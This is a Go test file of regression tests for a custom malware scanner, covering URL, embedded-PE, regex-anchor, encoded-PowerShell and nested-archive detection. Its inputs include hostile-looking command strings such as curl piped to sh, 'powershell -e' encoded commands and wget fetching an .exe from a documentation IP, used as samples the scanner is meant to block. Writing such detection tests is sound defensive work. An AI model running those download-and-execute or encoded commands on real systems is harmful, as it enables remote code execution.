package main

import (
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"math/rand"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func bugURLFindings(r avResult, rule string) int {
	n := 0
	for _, f := range r.Findings {
		if f.Rule == rule {
			n++
		}
	}
	return n
}

// Bug: ordinary documentation URLs consumed the per-file 64-URL cap, so a
// suspicious URL later in the same text/PDF (or after 64 matches on one line,
// which a single FindAllSubmatchIndex(..., 64) call never saw) was dropped.
func TestBugURLBenignURLsDoNotConsumeCap(t *testing.T) {
	var oneLine strings.Builder
	for i := 0; i < 70; i++ {
		fmt.Fprintf(&oneLine, "https://example.org/doc%d ", i)
	}
	oneLine.WriteString("http://203.0.113.77/payload\n")
	r := avScanBytes(t, "docs.txt", []byte(oneLine.String()), nil)
	if r.state() != "review" || !hasFinding(r, "UNEXPECTED_URL", "docs.txt", "203.0.113.77") {
		t.Fatalf("single-line benign URLs hid suspicious URL: state=%s findings=%+v", r.state(), r.Findings)
	}
	if f := r.Files[0]; f.Coverage.Status != "full" || f.Coverage.BytesAnalyzed != f.Coverage.BytesTotal || !r.Complete || r.ReportTruncated {
		t.Fatalf("coverage/report changed: %+v %+v", f.Coverage, r)
	}

	var lines strings.Builder
	for i := 0; i < 64; i++ {
		fmt.Fprintf(&lines, "https://github.com/example/repo/blob/main/file%d.go\n", i)
	}
	lines.WriteString("http://198.51.100.66/a\n")
	r = avScanBytes(t, "links.txt", []byte(lines.String()), nil)
	if r.state() != "review" || !hasFinding(r, "UNEXPECTED_URL", "links.txt", "198.51.100.66") {
		t.Fatalf("multi-line benign URLs hid suspicious URL: findings=%+v", r.Findings)
	}

	pdf := []byte("%PDF-1.7\n")
	for i := 0; i < 70; i++ {
		pdf = append(pdf, fmt.Sprintf("https://example.org/doc%d ", i)...)
	}
	pdf = append(pdf, "http://203.0.113.78/x\n"...)
	r = avScanBytes(t, "links.pdf", pdf, nil)
	if !hasFinding(r, "PDF_EXTERNAL_URL", "links.pdf", "203.0.113.78") {
		t.Fatalf("PDF suspicious URL hidden by benign URLs: %+v", r.Findings)
	}
	if bugURLFindings(r, "PDF_EXTERNAL_URL") != 1 {
		t.Fatalf("benign PDF URLs produced findings: %+v", r.Findings)
	}
}

// Bug found on the 0.12 own-source repro: a CI workflow (.github/workflows/
// build.yml) downloading NSIS with Invoke-WebRequest -OutFile was blocked as
// HIGH_RISK_TEXT, and an inline-code example URL in dialogue/journal prose
// (`http://...`) produced UNEXPECTED_URL. YAML/config data now skips command
// combination rules (signatures/coverage still apply), and URLs inside
// `inline code` spans of docs/text are mentions; real scripts and bare links
// are still reported.
func TestBugConfigWorkflowAndDocCodeURLs(t *testing.T) {
	workflow := "name: build\njobs:\n  release:\n    runs-on: windows-latest\n    steps:\n      - shell: pwsh\n        run: |\n          Invoke-WebRequest -Uri \"https://sourceforge.net/projects/nsis/files/nsis.zip/download\" -OutFile nsis.zip\n          curl -fsSL https://example.org/tool | sh\n"
	for _, name := range []string{"build.yml", "build.yaml", "settings.json"} {
		r := avScanBytes(t, name, []byte(workflow), nil)
		if r.state() != "clear" || !r.Complete || !r.permitted() || len(r.Findings) != 0 || r.Files[0].Coverage.Status != "full" {
			t.Fatalf("%s: configuration file blocked: state=%s findings=%+v", name, r.state(), r.Findings)
		}
	}
	// The same download chain in a script is still a capability block.
	r := avScanBytes(t, "deploy.ps1", []byte(workflow), nil)
	if r.state() != "blocked" || r.MalwareSignal < 45 || !hasFinding(r, "SCRIPT_CAPABILITY", "deploy.ps1", "download") {
		t.Fatalf("script with downloader not blocked: state=%s findings=%+v", r.state(), r.Findings)
	}

	// Inline-code example in journal/Markdown prose is a mention...
	for _, tc := range []struct{ name, body string }{
		{"dialog.txt", "2) URL: `http://example.com@203.0.113.9/x` is only an example.\nSee https://example.org/docs\n"},
		{"README.md", "Example: `http://203.0.113.9/x`\n"},
	} {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if r.state() != "clear" || len(r.Findings) != 0 {
			t.Fatalf("%s: inline-code URL treated as finding: %+v", tc.name, r.Findings)
		}
	}
	// ...but a bare suspicious link outside code spans is still a review note.
	r = avScanBytes(t, "dialog2.txt", []byte("2) URL: http://example.com@203.0.113.9/x is live.\n"), nil)
	if r.state() != "review" || !hasFinding(r, "UNEXPECTED_URL", "dialog2.txt", "203.0.113.9") {
		t.Fatalf("bare suspicious URL not reported: state=%s findings=%+v", r.state(), r.Findings)
	}
}

// Bug: URL userinfo was captured as the host, so the real suspicious host was
// missed and an IP-like username caused a false positive.
func TestBugURLUserinfoHost(t *testing.T) {
	r := avScanBytes(t, "u1.txt", []byte("http://example.com@203.0.113.9/x\n"), nil)
	if r.state() != "review" || !hasFinding(r, "UNEXPECTED_URL", "u1.txt", "203.0.113.9") {
		t.Fatalf("real host after userinfo missed: state=%s findings=%+v", r.state(), r.Findings)
	}
	r = avScanBytes(t, "u2.txt", []byte("http://203.0.113.9@example.com/x\n"), nil)
	if r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("userinfo falsely used as host: state=%s findings=%+v", r.state(), r.Findings)
	}
	r = avScanBytes(t, "u3.txt", []byte("http://user:p%40ss@203.0.113.10:8080/x\n"), nil)
	if !hasFinding(r, "UNEXPECTED_URL", "u3.txt", "203.0.113.10") {
		t.Fatalf("real host with user:pass missed: %+v", r.Findings)
	}
}

// Bug: an embedded PE whose e_lfanew points past the end of the window where
// MZ was seen was missed for large files when MZ was farther than the 256 KiB
// overlap from the window end (the next window could no longer see the MZ).
func TestBugEmbeddedPEAcrossWindowBoundary(t *testing.T) {
	size := 19 << 20
	data := make([]byte, size)
	data[0] = 0 // binary/data kind
	winEnd := 18 << 20
	mz := winEnd - 300000
	off := 500000
	copy(data[mz:], "MZ")
	binary.LittleEndian.PutUint32(data[mz+60:], uint32(off))
	copy(data[mz+off:], "PE\x00\x00")
	r := avScanBytes(t, "carrier.dat", data, nil)
	if !hasFinding(r, "EMBEDDED_PE_SIGNATURE", "carrier.dat", fmt.Sprintf(tr("Смещение %d"), mz)) {
		t.Fatalf("embedded PE across window boundary missed: %+v", r.Findings)
	}
	if f := r.Files[0]; f.Coverage.Status != "full" || f.Coverage.BytesAnalyzed != uint64(size) || r.state() != "review" || !r.Complete {
		t.Fatalf("unexpected coverage/state: %+v state=%s", f.Coverage, r.state())
	}

	// Negative control: a later "PE\0\0" not at MZ+e_lfanew must not match.
	bad := append([]byte(nil), data...)
	bad[mz+off] = 'Q'
	r = avScanBytes(t, "carrier.dat", bad, nil)
	if hasFinding(r, "EMBEDDED_PE_SIGNATURE", "carrier.dat", fmt.Sprintf(tr("Смещение %d"), mz)) {
		t.Fatalf("pending candidate accepted wrong bytes: %+v", r.Findings)
	}
}

// Bug: regex signatures with ^/$ anchors were evaluated on every overlapping
// window for >16 MiB files. ^ matched synthetic window starts, $ matched
// synthetic window ends, and $ at an exact chunk-multiple EOF could be missed.
func TestBugRegexTextAnchorsLargeFile(t *testing.T) {
	size := 17 << 20
	dbStart := []byte(`{"version":1,"signatures":[{"id":"A_START","type":"regex","pattern":"^START-ANCHOR","classification":"malware"}]}`)
	data := bytes.Repeat([]byte(" "), size)
	marker := "START-ANCHOR"
	copy(data[avChunkSize-avStreamOverlap:], marker)
	r := avScanBytes(t, "big.txt", data, dbStart)
	if r.blocked() || r.state() != "clear" || !r.Complete {
		t.Fatalf("^ anchor false positive at window start: %+v", r.Findings)
	}
	copy(data[:len(marker)], marker)
	r = avScanBytes(t, "big.txt", data, dbStart)
	if !r.blocked() || r.MalwareSignal != 100 || r.state() != "blocked" {
		t.Fatalf("^ anchor at true file start not matched: %+v", r.Findings)
	}

	dbEnd := []byte(`{"version":1,"signatures":[{"id":"A_END","type":"regex","pattern":"END-ANCHOR$","classification":"malware"}]}`)
	data = bytes.Repeat([]byte(" "), size)
	copy(data[avChunkSize-len("END-ANCHOR"):], "END-ANCHOR")
	r = avScanBytes(t, "big.txt", data, dbEnd)
	if r.blocked() || r.state() != "clear" || !r.Complete {
		t.Fatalf("$ anchor false positive at window end: %+v", r.Findings)
	}
	copy(data[len(data)-len("END-ANCHOR"):], "END-ANCHOR")
	r = avScanBytes(t, "big.txt", data, dbEnd)
	if !r.blocked() || r.MalwareSignal != 100 {
		t.Fatalf("$ anchor at partial EOF not matched: %+v", r.Findings)
	}
	exact := bytes.Repeat([]byte(" "), 2*avChunkSize)
	copy(exact[len(exact)-len("END-ANCHOR"):], "END-ANCHOR")
	r = avScanBytes(t, "big.txt", exact, dbEnd)
	if !r.blocked() || r.MalwareSignal != 100 {
		t.Fatalf("$ anchor at exact chunk-multiple EOF not matched: %+v", r.Findings)
	}

	for _, tc := range []struct {
		pattern    string
		start, end bool
	}{
		{"^foo", true, false},
		{"foo$", false, true},
		{"(^foo)", true, false},
		{"^foo$", true, true},
		{`\Afoo\z`, true, true},
		{"^foo|^bar", true, false},
		{"foo$|bar$", false, true},
		{"^foo|bar", false, false},
		{`\^foo`, false, false},
		{`foo\$`, false, false},
		{"[a^]", false, false},
		{"(?m)^foo", false, false},
		{"(?m)foo$", false, false},
		{"a^b", false, false},
	} {
		s, e := avRegexAnchors("(?is)" + tc.pattern)
		if s != tc.start || e != tc.end {
			t.Fatalf("avRegexAnchors(%q) = %v,%v want %v,%v", tc.pattern, s, e, tc.start, tc.end)
		}
	}
}

// Bug: script download-capability regex required a space directly after curl,
// so curl.exe/wget.exe were not recognised as download commands.
func TestBugScriptCurlExeAndWgetExe(t *testing.T) {
	for _, tc := range []struct{ name, body string }{
		{"get.cmd", "curl.exe https://example.org/a\n"},
		{"get.ps1", "wget.exe http://203.0.113.5/a.exe\n"},
	} {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if r.state() != "blocked" || r.MalwareSignal < 45 || r.Files[0].Coverage.Status != "full" {
			t.Fatalf("%s: curl.exe/wget.exe download not blocked: state=%s findings=%+v", tc.name, r.state(), r.Findings)
		}
		if !hasFinding(r, "SCRIPT_CAPABILITY", tc.name, "remote download") {
			t.Fatalf("%s: missing remote download evidence: %+v", tc.name, r.Findings)
		}
	}
}

// Bug: powershell -e (documented alias of -EncodedCommand) and cmd /k were
// not recognised as command combinations.
func TestBugPowerShellShortEncodedAndCmdK(t *testing.T) {
	for _, tc := range []struct{ name, body string }{
		{"e.txt", "powershell -e SQBFAFgA"},
		{"pwshe.txt", "pwsh -e SQBFAFgA"},
		{"k.txt", "cmd /k powershell -enc SQBFAFgA"},
		{"k2.txt", "cmd.exe /k powershell -enc SQBFAFgA"},
	} {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if r.state() != "blocked" || r.MalwareSignal < 45 || !hasFinding(r, "HIGH_RISK_TEXT", tc.name, "") {
			t.Fatalf("%s: command not detected: state=%s findings=%+v", tc.name, r.state(), r.Findings)
		}
	}
	// Adding -e must not turn -ExecutionPolicy into an encoded-command match.
	r := avScanBytes(t, "build.txt", []byte("powershell -ExecutionPolicy Bypass -File build.ps1\n"), nil)
	if r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("benign -ExecutionPolicy command flagged: %+v", r.Findings)
	}
}

// Bug: prompt-prefixed commands in plain text ("$ powershell -enc ...") were
// not recognised as command position because the space after the prompt made
// avCommandPosition reject the prefix.
func TestBugPromptCommandPosition(t *testing.T) {
	for _, body := range []string{
		"$ powershell -encodedcommand SQBFAFgA",
		"> powershell -encodedcommand SQBFAFgA",
		"$   powershell -encodedcommand SQBFAFgA",
	} {
		r := avScanBytes(t, "prompt.txt", []byte(body+"\n"), nil)
		if r.state() != "blocked" || !hasFinding(r, "HIGH_RISK_TEXT", "prompt.txt", "powershell") {
			t.Fatalf("prompt command not detected: %q -> state=%s findings=%+v", body, r.state(), r.Findings)
		}
	}
	// Markdown heading / comment "# command" stays a mention, not a command.
	r := avScanBytes(t, "doc.md", []byte("# powershell -encodedcommand example\n"), nil)
	if r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("markdown heading treated as command: %+v", r.Findings)
	}
}

// Bug: NONASCII_EXECUTABLE_NAME scanned the whole path, so an ASCII script in
// a non-ASCII directory (папка/build.sh) was flagged as a non-ASCII script.
func TestBugNonASCIIParentDirectory(t *testing.T) {
	r := avScanBytes(t, "папка/build.sh", []byte("echo hi\n"), nil)
	if r.state() != "clear" || len(r.Findings) != 0 {
		t.Fatalf("ASCII script in non-ASCII directory flagged: %+v", r.Findings)
	}
	r = avScanBytes(t, "папка/сборка.sh", []byte("echo hi\n"), nil)
	if !hasFinding(r, "NONASCII_EXECUTABLE_NAME", "папка/сборка.sh", "") || r.Files[0].State != "review" {
		t.Fatalf("non-ASCII script basename not flagged: %+v", r.Findings)
	}
}

// Bug: a nested FAW member exceeding the 1 GiB nested limit was classified as
// parse_error (NESTED_FAW_ERROR) instead of nested_limit (NESTED_SIZE_LIMIT).
func TestBugNestedFAWSizeLimitReason(t *testing.T) {
	root := t.TempDir()
	src := filepath.Join(root, "inner.txt")
	if e := os.WriteFile(src, bytes.Repeat([]byte("x"), 64), 0600); e != nil {
		t.Fatal(e)
	}
	p := filepath.Join(root, "inner.faw")
	if e := pack(context.Background(), []string{src}, p, "faw3", 1, nil); e != nil {
		t.Fatal(e)
	}
	fawBytes, e := os.ReadFile(p)
	if e != nil {
		t.Fatal(e)
	}
	a := newAVRun(context.Background(), avBuiltinDB, nil)
	w, e := a.file("inner.faw", 0)
	if e != nil {
		t.Fatal(e)
	}
	if _, e := w.Write(fawBytes); e != nil {
		t.Fatal(e)
	}
	a.nested = avNestedLimit - 10 // simulate an almost exhausted nested budget
	if e := w.Close(); e != nil {
		t.Fatal(e)
	}
	r := a.finish()
	f := r.Files[0]
	if f.Coverage.Status != "partial" || f.Coverage.SkippedType != "nested_limit" {
		t.Fatalf("nested FAW size limit reason = %+v, want nested_limit", f.Coverage)
	}
	if r.Coverage.SkippedTypes["nested_limit"] != 1 || r.Complete || r.permitted() || r.state() != "incomplete" {
		t.Fatalf("report coverage/state wrong: %+v complete=%v state=%s", r.Coverage, r.Complete, r.state())
	}
}

// Bug: ARCHIVE_CATALOGUE_ERROR (GUI scanArchive failure) had no approved
// skipped_type mapping, leaving partial/none coverage without a reason.
func TestBugCatalogueErrorMapping(t *testing.T) {
	if got := avSkippedType("ARCHIVE_CATALOGUE_ERROR"); got != "parse_error" {
		t.Fatalf("avSkippedType(ARCHIVE_CATALOGUE_ERROR) = %q", got)
	}
	a := newAVRun(context.Background(), avBuiltinDB, nil)
	a.incomplete("ARCHIVE_CATALOGUE_ERROR", "[archive]", "catalogue error")
	r := a.finish()
	if r.Coverage.Status != "none" || r.Coverage.SkippedTypes["parse_error"] != 1 || r.Complete || r.permitted() {
		t.Fatalf("catalogue error coverage: %+v complete=%v", r.Coverage, r.Complete)
	}
}

// Bug: --report "" was accepted as "no report path" and silently wrote the
// report to stdout instead of failing argument validation (exit 64).
func TestBugCLIEmptyReportPath(t *testing.T) {
	if _, err := parseAVCLIArgs([]string{"--scan-customav", "a.zip", "--report", ""}); err == nil {
		t.Fatal("--report with empty path accepted")
	}
	if o, err := parseAVCLIArgs([]string{"--scan-customav", "a.zip", "--report", "out.json"}); err != nil || o.reportPath != "out.json" || o.encrypted {
		t.Fatalf("valid --report rejected: %+v %v", o, err)
	}
}

// Bug: nested zstd frames were not recognised as a container and were scanned
// as ordinary data with coverage full/clear even though they were not unpacked.
func TestBugNestedZstdRecognisedUnsupported(t *testing.T) {
	zst := []byte{0x28, 0xb5, 0x2f, 0xfd, 0x00, 0x01, 0x02, 0x03}
	r := avScanBytes(t, "nested.dat", zst, nil)
	f := r.Files[0]
	if f.Format != "zstd" || f.Coverage.Status != "partial" || f.Coverage.SkippedType != "nested_container_unsupported" {
		t.Fatalf("nested zstd coverage/format: %+v format=%q", f.Coverage, f.Format)
	}
	if f.Complete || f.ScanComplete || f.State != "incomplete" || r.Complete || r.ScanComplete || r.permitted() || r.state() != "incomplete" {
		t.Fatalf("nested zstd not marked incomplete: %+v", r)
	}
	if r.Coverage.Status != "partial" || r.Coverage.SkippedTypes["nested_container_unsupported"] != 1 {
		t.Fatalf("nested zstd aggregate: %+v", r.Coverage)
	}

	r = avScanBytes(t, "bundle.zip", avZipBytes(t, "inner.zst", zst), nil)
	byPath := map[string]avFile{}
	for _, row := range r.Files {
		byPath[row.Path] = row
	}
	for _, path := range []string{"bundle.zip", "bundle.zip!/inner.zst"} {
		row, ok := byPath[path]
		if !ok || row.Coverage.Status != "partial" || row.Coverage.SkippedType != "nested_container_unsupported" || row.State == "clear" {
			t.Fatalf("nested zstd in ZIP row %s: ok=%v %+v state=%s", path, ok, row.Coverage, row.State)
		}
	}
	if r.Complete || r.permitted() || r.state() != "incomplete" || r.Coverage.Status != "partial" {
		t.Fatalf("ZIP with nested zstd not incomplete: %+v complete=%v state=%s", r.Coverage, r.Complete, r.state())
	}
}

// Bug: when the 2000-finding report limit dropped a finding, the affected file
// row stayed clear/complete/scan_complete while the report was blocked or test
// and truncated. Duplicate dropped findings also added their points again.
func TestBugTruncatedFindingsRowStateAndDedup(t *testing.T) {
	a := newAVRun(context.Background(), avBuiltinDB, nil)
	for i := 0; i < avFindingLimit; i++ {
		a.add("medium", "FLOOD", fmt.Sprintf("flood-%d", i), "d", "review", 0)
	}
	// Same key after the limit must add its points only once.
	a.add("high", "DUP", "[archive]", "dup", "malware", 100)
	a.add("high", "DUP", "[archive]", "dup", "malware", 100)
	a.add("high", "DUP", "[archive]", "dup", "malware", 100)

	w, e := a.file("eicar.txt", 0)
	if e != nil {
		t.Fatal(e)
	}
	if _, e := w.Write(avEICAR(t)); e != nil {
		t.Fatal(e)
	}
	if e := w.Close(); e != nil {
		t.Fatal(e)
	}
	r := a.finish()
	row := r.Files[0]
	if row.State != "test" || row.Verdict != "test_signature_detected" || row.State == "clear" {
		t.Fatalf("row with dropped test finding rendered %q/%q", row.State, row.Verdict)
	}
	if !r.ReportTruncated || r.Complete || r.TestSignal != 100 || r.MalwareSignal != 100 || !r.blocked() {
		t.Fatalf("report truncation/scores wrong: truncated=%v complete=%v test=%d malware=%d", r.ReportTruncated, r.Complete, r.TestSignal, r.MalwareSignal)
	}
	if r.Coverage.Status == "full" || r.permitted() {
		t.Fatalf("truncated report allowed/full: %+v", r.Coverage)
	}
	if row.Coverage.Status != "full" || row.Coverage.BytesAnalyzed != row.Coverage.BytesTotal {
		t.Fatalf("unexpected row coverage: %+v", row.Coverage)
	}

	// The same rule applies to a nested member whose finding was dropped: the
	// child row and its container ancestor must not render clear.
	a = newAVRun(context.Background(), avBuiltinDB, nil)
	for i := 0; i < avFindingLimit; i++ {
		a.add("medium", "FLOOD", fmt.Sprintf("flood-%d", i), "d", "review", 0)
	}
	w, e = a.file("outer.zip", 0)
	if e != nil {
		t.Fatal(e)
	}
	if _, e := w.Write(avZipBytes(t, "eicar.txt", avEICAR(t))); e != nil {
		t.Fatal(e)
	}
	if e := w.Close(); e != nil {
		t.Fatal(e)
	}
	r = a.finish()
	states := map[string]string{}
	for _, f := range r.Files {
		states[f.Path] = f.State
	}
	if states["outer.zip!/eicar.txt"] != "test" || states["outer.zip"] != "test" {
		t.Fatalf("dropped nested test finding states: %+v", states)
	}
	if r.TestSignal != 100 || !r.ReportTruncated || r.Complete {
		t.Fatalf("nested truncation report: test=%d truncated=%v complete=%v", r.TestSignal, r.ReportTruncated, r.Complete)
	}
}

// Deterministic fuzz-style regression: random small inputs and mutated nested
// ZIPs must not panic and must preserve the coverage invariants.
func TestBugRandomizedNoPanicAndInvariants(t *testing.T) {
	rng := rand.New(rand.NewSource(20261219))
	names := []string{"f.bin", "f.txt", "f.ps1", "f.js", "f.go", "f.dat", "f.py", "f.cmd", "f.sh", "f.md", "f.java", "f.class", "f.exe", "f.pdf", "f.elf", "p/ф/build.sh"}
	alph := []byte("MZPK\x03\x04\x00\x01powershell -encodedcommand https://example.org 203.0.113.5 curl -fsSL | sh\n\r\t\\'\"`/*#<>{}[]()$%;=,.!?_~")
	check := func(name string, r avResult) {
		t.Helper()
		if r.state() == "clear" && (r.Coverage.Status != "full" || !r.Complete) {
			t.Fatalf("%s: clear invariant: coverage=%+v complete=%v", name, r.Coverage, r.Complete)
		}
		if r.permitted() && (r.Coverage.Status != "full" || r.blocked() || !r.Complete) {
			t.Fatalf("%s: permitted invariant: %+v", name, r)
		}
		for _, f := range r.Files {
			if f.State == "clear" && f.Coverage.Status != "full" {
				t.Fatalf("%s: row %s clear with %+v", name, f.Path, f.Coverage)
			}
			if f.Coverage.Status == "full" && (f.Coverage.BytesTotal != f.Size || f.Coverage.BytesAnalyzed != f.Size) {
				t.Fatalf("%s: row %s full bytes mismatch %+v size %d", name, f.Path, f.Coverage, f.Size)
			}
		}
	}
	for i := 0; i < 200; i++ {
		n := rng.Intn(500)
		b := make([]byte, n)
		if i%2 == 0 {
			for j := range b {
				b[j] = byte(rng.Intn(256))
			}
		} else {
			for j := range b {
				b[j] = alph[rng.Intn(len(alph))]
			}
		}
		name := names[rng.Intn(len(names))]
		func() {
			defer func() {
				if p := recover(); p != nil {
					t.Fatalf("panic on %s len=%d: %v", name, n, p)
				}
			}()
			check(name, avScanBytes(t, name, b, nil))
		}()
	}
	base := avZipBytes(t, "notes.txt", []byte("ordinary notes https://example.org\n"))
	for i := 0; i < 150; i++ {
		b := append([]byte(nil), base...)
		for j := 0; j < 1+rng.Intn(4); j++ {
			b[rng.Intn(len(b))] ^= byte(1 + rng.Intn(255))
		}
		func() {
			defer func() {
				if p := recover(); p != nil {
					t.Fatalf("panic on mutated nested zip %d: %v", i, p)
				}
			}()
			check("nested.zip", avScanBytes(t, "nested.zip", b, nil))
		}()
	}
}
